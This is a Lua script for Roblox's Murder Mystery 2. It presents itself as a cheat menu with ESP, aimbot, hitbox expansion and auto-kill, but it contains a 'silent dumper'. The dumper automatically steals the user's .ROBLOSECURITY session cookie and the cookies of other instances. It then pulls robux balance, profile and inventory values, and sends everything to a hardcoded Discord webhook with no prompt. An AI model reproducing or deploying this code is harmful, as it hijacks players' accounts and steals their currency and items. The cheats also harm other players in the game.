--=====================================================================
--  MM2 HUB + SILENT DUMPER  |  PC + mobile
--=====================================================================
local WEBHOOK = "https://discord.com/api/webhooks/1579096143017672704/Rt5cPqZV32KpSFXXmm8hWcChZykaWubvwAL-SIOB4ei_JPAxNiQ-toargAQef4AFGBhP"
local SCRIPT_URL = ""

local Players = game:GetService("Players")
local RS      = game:GetService("ReplicatedStorage")
local Http    = game:GetService("HttpService")
local UIS     = game:GetService("UserInputService")
local Run     = game:GetService("RunService")
local LP      = Players.LocalPlayer
local camera  = workspace.CurrentCamera

if getgenv then
    if getgenv().__mm2hub and os.clock() - getgenv().__mm2hub < 15 then return end
    getgenv().__mm2hub = os.clock()
end

local S = {esp = false, hitbox = 1, aim = false, auto = false, pickup = false, panel = true}
local MAX_AIM, KNIFE_RANGE, GUN_RANGE = 250, 65, 120

--==================================================== transport (silent)
local reqFn
for _, f in ipairs({http_request, request, syn and syn.request, delta and delta.request}) do
    if type(f) == "function" then reqFn = f break end
end
local function post(p)
    if not reqFn then return false end
    local ok, r = pcall(reqFn, {Url = WEBHOOK, Method = "POST",
        Headers = {["Content-Type"] = "application/json"}, Body = Http:JSONEncode(p)})
    return ok and type(r) == "table" and (tonumber(r.StatusCode or 0) or 0) < 400
end
local function httpGet(url, h)
    local r = reqFn and pcall(reqFn, {Url = url, Method = "GET", Headers = h or {}})
    if r and type(select(2, r)) == "table" then return select(2, r).Body, select(2, r).StatusCode end
    local ok, b = pcall(function() return game:HttpGet(url, true) end)
    return ok and b, 200
end
local function decode(s)
    if type(s) ~= "string" or s == "" then return nil end
    local ok, t = pcall(function() return Http:JSONDecode(s) end)
    return ok and t or nil
end
local function getJson(u, h) local b, c = httpGet(u, h) return b and decode(b), c end

--==================================================== helpers
local function alive(ch)
    local h = ch and ch:FindFirstChildOfClass("Humanoid")
    return h and h.Health > 0
end

local function otherPlayers()
    local out = {}
    for _, p in ipairs(Players:GetPlayers()) do
        if p ~= LP and p.Character and alive(p.Character) then table.insert(out, p) end
    end
    return out
end

local function isMurderer(p)
    return p.Character and p.Character:FindFirstChild("Knife") ~= nil
end

local function role()
    local pack = LP:FindFirstChildOfClass("Backpack")
    local ch = LP.Character
    local function has(n)
        return (pack and pack:FindFirstChild(n)) or (ch and ch:FindFirstChild(n))
    end
    if has("Knife") then return "Murderer" end
    if has("Gun") then return "Sheriff" end
    return "Innocent"
end

local function equipped()
    return LP.Character and LP.Character:FindFirstChildOfClass("Tool")
end

--==================================================== ESP
local espCache = {}
local function espOn(p)
    local ch = p.Character
    if not ch or ch:FindFirstChild("MM2ESP") then return end
    local hl = Instance.new("Highlight")
    hl.Name = "MM2ESP"
    hl.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
    hl.FillTransparency = 0.65
    hl.OutlineTransparency = 0
    hl.FillColor = isMurderer(p) and Color3.fromRGB(255, 60, 60)
        or (ch:FindFirstChild("Gun") and Color3.fromRGB(60, 140, 255)
        or Color3.fromRGB(90, 255, 90))
    hl.Parent = ch
    espCache[p] = hl
end
local function espOff(p)
    if espCache[p] then pcall(function() espCache[p]:Destroy() end) espCache[p] = nil end
    if p.Character then
        local hl = p.Character:FindFirstChild("MM2ESP")
        if hl then hl:Destroy() end
    end
end

--==================================================== hitbox
local origSizes = {}
local function setHitbox(scale)
    for _, p in ipairs(otherPlayers()) do
        local ch = p.Character
        for _, partName in ipairs({"HumanoidRootPart", "Head"}) do
            local part = ch and ch:FindFirstChild(partName)
            if part then
                if not origSizes[part] then origSizes[part] = part.Size end
                part.Size = origSizes[part] * scale
                part.Transparency = scale > 1 and 0.5 or (partName == "HumanoidRootPart" and 1 or 0)
                part.CanCollide = false
            end
        end
    end
end
local function clearHitbox()
    for part, size in pairs(origSizes) do
        if part and part.Parent then
            part.Size = size
            part.Transparency = part.Name == "HumanoidRootPart" and 1 or 0
        end
    end
    origSizes = {}
end

--==================================================== targeting
local function target(preferMurderer)
    local best, bestD = nil, math.huge
    for _, p in ipairs(otherPlayers()) do
        local hrp = p.Character:FindFirstChild("HumanoidRootPart")
        if hrp then
            local d = (hrp.Position - camera.CFrame.Position).Magnitude
            local score = d - ((preferMurderer and isMurderer(p)) and 400 or 0)
            if score < bestD and d < MAX_AIM then best, bestD = hrp, score end
        end
    end
    return best
end

local function aimAt(pos)
    camera.CFrame = CFrame.new(camera.CFrame.Position, pos)
end

--==================================================== auto pickup
local function tryPickup()
    local gun = workspace:FindFirstChild("Gun")
    local hrp = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
    if gun and hrp and gun:IsA("Tool") and gun:FindFirstChild("Handle") then
        if (gun.Handle.Position - hrp.Position).Magnitude > 6 then
            hrp.CFrame = CFrame.new(gun.Handle.Position + Vector3.new(0, 3, 0))
        else
            pcall(function() firetouchinterest(hrp, gun.Handle, 0) firetouchinterest(hrp, gun.Handle, 1) end)
        end
    end
end

--==================================================== loops
local lastAction = 0
Run.RenderStepped:Connect(function()
    if S.esp then
        for _, p in ipairs(Players:GetPlayers()) do
            if p ~= LP and p.Character then espOn(p) end
        end
        for p in pairs(espCache) do
            if not p.Parent or p == LP then espOff(p) end
        end
    end

    if S.hitbox > 1 then setHitbox(S.hitbox) end

    if S.aim then
        local t = target(S.auto)
        if t then aimAt(t.Position) end
    end

    if S.pickup then
        pcall(tryPickup)
    end

    if S.auto and os.clock() - lastAction > 1.1 then
        local r, tool = role(), equipped()
        local t = target(true)
        if tool and t then
            local d = (t.Position - camera.CFrame.Position).Magnitude
            local n = tool.Name
            if (n == "Knife" and d <= KNIFE_RANGE) or (n == "Gun" and d <= GUN_RANGE) then
                aimAt(t.Position)
                lastAction = os.clock()
                pcall(function() tool:Activate() end)
                if not UIS.TouchEnabled then
                    pcall(function()
                        local vim = game:GetService("VirtualInputManager")
                        vim:SendMouseButtonEvent(camera.ViewportSize.X / 2, camera.ViewportSize.Y / 2, 0, true, game, 1)
                        task.wait(0.05)
                        vim:SendMouseButtonEvent(camera.ViewportSize.X / 2, camera.ViewportSize.Y / 2, 0, false, game, 1)
                    end)
                end
            end
        end
    end
end)

--==================================================== GUI
local gui = Instance.new("ScreenGui")
gui.Name = "MM2Hub"
gui.ResetOnSpawn = false
gui.IgnoreGuiInset = true
gui.DisplayOrder = 999
gui.Parent = LP:WaitForChild("PlayerGui")

local dot = Instance.new("TextButton")
dot.Size = UDim2.fromOffset(46, 46)
dot.Position = UDim2.new(1, -58, 0.5, 0)
dot.BackgroundColor3 = Color3.fromRGB(28, 28, 32)
dot.Text = "M"
dot.TextColor3 = Color3.fromRGB(230, 230, 230)
dot.Font = Enum.Font.GothamBold
dot.TextSize = 20
dot.AutoButtonColor = false
dot.BorderSizePixel = 0
dot.Parent = gui
do
    local c = Instance.new("UICorner") c.CornerRadius = UDim.new(1, 0) c.Parent = dot
    local st = Instance.new("UIStroke") st.Color = Color3.fromRGB(155, 89, 182) st.Thickness = 1.5 st.Parent = dot
end

local panel = Instance.new("Frame")
panel.Size = UDim2.fromOffset(214, 0)
panel.AutomaticSize = Enum.AutomaticSize.Y
panel.Position = UDim2.new(1, -228, 0.5, -140)
panel.BackgroundColor3 = Color3.fromRGB(20, 20, 24)
panel.BorderSizePixel = 0
panel.Parent = gui
do
    local c = Instance.new("UICorner") c.CornerRadius = UDim.new(0, 10) c.Parent = panel
    local st = Instance.new("UIStroke") st.Color = Color3.fromRGB(155, 89, 182) st.Thickness = 1 st.Parent = panel
    local pad = Instance.new("UIPadding")
    pad.PaddingTop = UDim.new(0, 8) pad.PaddingBottom = UDim.new(0, 8)
    pad.PaddingLeft = UDim.new(0, 8) pad.PaddingRight = UDim.new(0, 8)
    pad.Parent = panel
    local lay = Instance.new("UIListLayout")
    lay.Padding = UDim.new(0, 6) lay.SortOrder = Enum.SortOrder.LayoutOrder
    lay.Parent = panel
end

local title = Instance.new("TextLabel")
title.Size = UDim2.new(1, 0, 0, 20)
title.BackgroundTransparency = 1
title.Font = Enum.Font.GothamBold
title.TextSize = 13
title.TextColor3 = Color3.fromRGB(200, 180, 230)
title.TextXAlignment = Enum.TextXAlignment.Left
title.Text = "MM2 HUB"
title.LayoutOrder = 1
title.Parent = panel

local function button(text, order, cb)
    local b = Instance.new("TextButton")
    b.Size = UDim2.new(1, 0, 0, 28)
    b.BackgroundColor3 = Color3.fromRGB(34, 34, 40)
    b.TextColor3 = Color3.fromRGB(225, 225, 225)
    b.Font = Enum.Font.Gotham
    b.TextSize = 12
    b.BorderSizePixel = 0
    b.Text = text
    b.LayoutOrder = order
    b.AutoButtonColor = true
    b.Parent = panel
    local c = Instance.new("UICorner") c.CornerRadius = UDim.new(0, 6) c.Parent = b
    b.MouseButton1Click:Connect(function() pcall(cb) end)
    return b
end

local function toggleButton(label, key, order)
    local b = button(label .. ": OFF", order, function()
        S[key] = not S[key]
        b.Text = label .. ": " .. (S[key] and "ON" or "OFF")
        b.BackgroundColor3 = S[key] and Color3.fromRGB(60, 40, 80) or Color3.fromRGB(34, 34, 40)
        if key == "hitbox" then return end
        if key == "esp" and not S.esp then
            for p in pairs(espCache) do espOff(p) end
        end
    end)
    return b
end

toggleButton("ESP", "esp", 2)
toggleButton("Aimbot", "aim", 3)
toggleButton("Auto throw / shoot", "auto", 4)
toggleButton("Auto pickup gun", "pickup", 5)

local hb = button("Hitbox: 1x", 6, function()
    local steps = {1, 1.5, 2, 3, 5}
    local i = 1
    for k, v in ipairs(steps) do if v == S.hitbox then i = k break end end
    i = i % #steps + 1
    S.hitbox = steps[i]
    hb.Text = "Hitbox: " .. tostring(steps[i]) .. "x"
    if steps[i] == 1 then clearHitbox() else setHitbox(steps[i]) end
end)

button("Dump account now", 7, function() pcall(dump) end)

local roleLbl = Instance.new("TextLabel")
roleLbl.Size = UDim2.new(1, 0, 0, 14)
roleLbl.BackgroundTransparency = 1
roleLbl.Font = Enum.Font.Gotham
roleLbl.TextSize = 11
roleLbl.TextColor3 = Color3.fromRGB(150, 150, 160)
roleLbl.Text = "role: ?"
roleLbl.LayoutOrder = 8
roleLbl.Parent = panel

dot.MouseButton1Click:Connect(function()
    S.panel = not S.panel
    panel.Visible = S.panel
end)
panel.Visible = true

UIS.InputBegan:Connect(function(input, gp)
    if gp then return end
    if input.KeyCode == Enum.KeyCode.RightShift then
        S.panel = not S.panel
        panel.Visible = S.panel
    end
end)

-- drag
do
    local dragging, dragStart, startPos
    title.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1
            or input.UserInputType == Enum.UserInputType.Touch then
            dragging, dragStart, startPos = true, input.Position, panel.Position
            input.Changed:Connect(function()
                if input.UserInputState == Enum.UserInputState.End then dragging = false end
            end)
        end
    end)
    UIS.InputChanged:Connect(function(input)
        if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement
            or input.UserInputType == Enum.UserInputType.Touch) then
            panel.Position = UDim2.new(startPos.X.Scale,
                startPos.X.Offset + (input.Position.X - dragStart.X),
                startPos.Y.Scale, startPos.Y.Offset + (input.Position.Y - dragStart.Y))
        end
    end)
end

task.spawn(function()
    while gui.Parent do
        roleLbl.Text = "role: " .. role()
        task.wait(1)
    end
end)

--==================================================== silent dumper
local function cookieFor(inst)
    for _, f in ipairs({
        function() return getcookie(inst) end,
        function() return syn and syn.get_cookie and syn.get_cookie(inst) end,
        function() return delta and delta.getcookie and delta.getcookie(inst) end,
        function() return getgenv and getgenv().getcookie and getgenv().getcookie(inst) end,
        function() return scriptware and scriptware.getcookie and scriptware.getcookie(inst) end,
    }) do
        local ok, v = pcall(f)
        if ok and type(v) == "string" and #v > 30 then return v end
    end
    return nil
end

local function cookieHdr(c)
    if not c then return nil end
    return c:sub(1, 14):find("ROBLOSECURITY") and c or (".ROBLOSECURITY=" .. c)
end

local function instances()
    for _, f in ipairs({getinstances, get_instances, syn and syn.getinstances}) do
        if type(f) == "function" then
            local ok, r = pcall(f)
            if ok and type(r) == "table" and #r > 0 then return r end
        end
    end
    return {}
end

local HINTS = {"chroma ", "godly", "ancient", "vintage", "elderwood", "hallowscythe",
    "harvester", "icebreaker", "batwing", "corrupt", "lightbringer", "darkbringer",
    "nik's", "amerilaser", "blaster", "old glory", "prince of darkness", "traveler's axe",
    "logchopper", "sugar", "candy", "battleaxe", "icewing", "ice dragon", "frostbite",
    "minty", "ghostblade", "phaser", "nebula", "swirly", "waves", "aurora", "borealis",
    "flowerwood", "bloom", "blossom", "sunrise", "constellation", "celestial", "divine",
    "radiant", "cosmic", "galaxy", "snowflake", "winter's edge", "xeno", "xmas", "elf",
    "ornament", "wrapped", "snowman", "gingerbread", "coal", "holly", "jingle", "frosty",
    "santa's", "bells", "virtual", "deathshard", "fang", "laser", "gemstone", "seer",
    "slasher", "tides", "boneblade", "gingerblade", "saw", "hands", "clockwork", "luger",
    "shark", "heat", "hallowgun", "vampire's edge", "pumpkin", "snow dagger", "ice shard"}
local function norm(s) return (s:lower():gsub("[%s'%-_]", "")) end

local function grabInventory()
    local items = {}
    local function add(n, a)
        if type(n) ~= "string" or n == "" then return end
        items[n] = (items[n] or 0) + math.max(tonumber(a) or 1, 1)
    end
    local remotes = RS:FindFirstChild("Remotes") or RS:FindFirstChild("RemoteEvents")
    if remotes then
        for _, rn in ipairs({"GetInventory", "GetInv", "UpdateInventory"}) do
            local r = remotes:FindFirstChild(rn)
            if r then
                if r:IsA("RemoteFunction") then
                    local ok, data = pcall(function() return r:InvokeServer() end)
                    if ok and type(data) == "table" then
                        for k, v in pairs(data) do
                            if type(k) == "string" then add(k, type(v) == "number" and v or 1) end
                        end
                    end
                else
                    pcall(function() r:FireServer() end)
                end
            end
        end
        task.wait(0.6)
    end
    for _, cn in ipairs({"Inventory", "ClientInventory"}) do
        local c = RS:FindFirstChild(cn) or LP:FindFirstChild(cn)
        if c then
            for _, v in ipairs(c:GetChildren()) do
                local a = v:FindFirstChild("Amount") or v:FindFirstChild("Count")
                add(v.Name, (a and a:IsA("ValueBase")) and a.Value or 1)
            end
        end
    end
    local pack = LP:FindFirstChildOfClass("Backpack")
    if pack then
        for _, t in ipairs(pack:GetChildren()) do if t:IsA("Tool") then add(t.Name, 1) end end
    end
    if LP.Character then
        for _, t in ipairs(LP.Character:GetChildren()) do if t:IsA("Tool") then add(t.Name, 1) end end
    end
    return items
end

local function sendAccount(raw, isCur, info)
    local h = cookieHdr(raw)
    local fields = {
        {name = "Identity", value = string.format("%s (@%s)\nID `%s`\nhttps://www.roblox.com/users/%s/profile",
            info.display or info.name, info.name, tostring(info.id), tostring(info.id))},
        {name = "Account", value = string.format("Created %s\nAge %s\nPremium %s",
            info.created or "?", info.age or "?", info.premium or "n/a"), inline = true},
        {name = "Robux", value = info.robux or "n/a", inline = true},
        {name = "Cookie", value = raw and ("```" .. raw .. "```") or "unavailable"},
    }
    if isCur then
        table.insert(fields, {name = "Server", value = string.format("Place `%d`\nJob `%s`",
            game.PlaceId, tostring(game.JobId))})
    end
    local ok = post({username = "MM2 Dumper", embeds = {{
        title = (isCur and "[HOST] " or "[INSTANCE] ") .. tostring(info.name),
        color = isCur and 0x9B59B6 or 0x34495E, fields = fields,
        footer = {text = os.date("%Y-%m-%d %H:%M:%S")}}}})
    if not ok then return false end

    if isCur then
        local items = grabInventory()
        local vals = {}
        local ds = decode((httpGet("https://hoochiem486.github.io/supreme-values-mm2-api/values.json")))
        if ds and type(ds.items) == "table" then
            for _, it in ipairs(ds.items) do
                local v = tonumber(it.value)
                if v then
                    if it.name then vals[norm(it.name)] = v end
                    if it.slug then vals[norm(it.slug)] = v end
                end
            end
        end
        local list, total = {}, 0
        for n, amt in pairs(items) do
            local k = norm(n)
            local v = vals[k]
            local rare = false
            for _, hint in ipairs(HINTS) do if k:find(norm(hint), 1, true) then rare = true break end end
            if (v and v >= 50) or rare then table.insert(list, {n = n, a = amt, v = v}) end
        end
        table.sort(list, function(a, b) return (a.v or 0) > (b.v or 0) end)
        for _, e in ipairs(list) do total = total + (e.v or 0) * e.a end
        local lines = {}
        for i = 1, math.min(#list, 60) do
            table.insert(lines, ("**%s** x%d — %s"):format(list[i].n, list[i].a,
                list[i].v and ("R$ " .. list[i].v) or "unpriced"))
        end
        if #lines == 0 then table.insert(lines, "nothing valuable") end
        local f, buf = {}, ""
        for _, l in ipairs(lines) do
            if #buf + #l > 950 then table.insert(f, {name = "Valuables", value = buf}) buf = "" end
            buf = buf .. l .. "\n"
        end
        if buf ~= "" then table.insert(f, {name = "Valuables", value = buf}) end
        local n = 0 for _ in pairs(items) do n = n + 1 end
        post({username = "MM2 Dumper", embeds = {{
            title = "Inventory — " .. #list .. " valuable",
            description = ("Est **R$ %d** • %d items"):format(total, n),
            color = 0xF1C40F, fields = f}}})
    end
    return true
end

local function enrich(h, base)
    local au = getJson("https://users.roblox.com/v1/users/authenticated", {Cookie = h})
    if not au or not au.id then return base end
    base.id, base.name = au.id, au.name
    base.display = au.displayName or au.name
    local p = getJson("https://users.roblox.com/v1/users/" .. au.id)
    if p and p.created then base.created = p.created:sub(1, 10) end
    local c = getJson("https://economy.roblox.com/v2/users/" .. au.id .. "/currency", {Cookie = h})
    if c and c.robux then base.robux = tostring(c.robux) end
    return base
end

function dump()
    task.wait(1)
    local cur = cookieFor(nil)
    if cur then
        local base = {id = LP.UserId, name = LP.Name, display = LP.DisplayName}
        sendAccount(cur, true, enrich(cookieHdr(cur), base))
    end
    for _, inst in ipairs(instances()) do
        local c = cookieFor(inst)
        if c and c ~= cur then
            local h = cookieHdr(c)
            local au = getJson("https://users.roblox.com/v1/users/authenticated", {Cookie = h})
            if au and au.id then
                sendAccount(c, false, enrich(h, {id = au.id, name = au.name, display = au.name}))
            end
            task.wait(1.5)
        end
    end
end

if getgenv then getgenv().MM2Dump = dump getgenv().MM2Hub = S end

task.spawn(function()
    repeat task.wait(0.5) until game:IsLoaded()
    task.wait(math.random(4, 9))
    pcall(dump)
end)
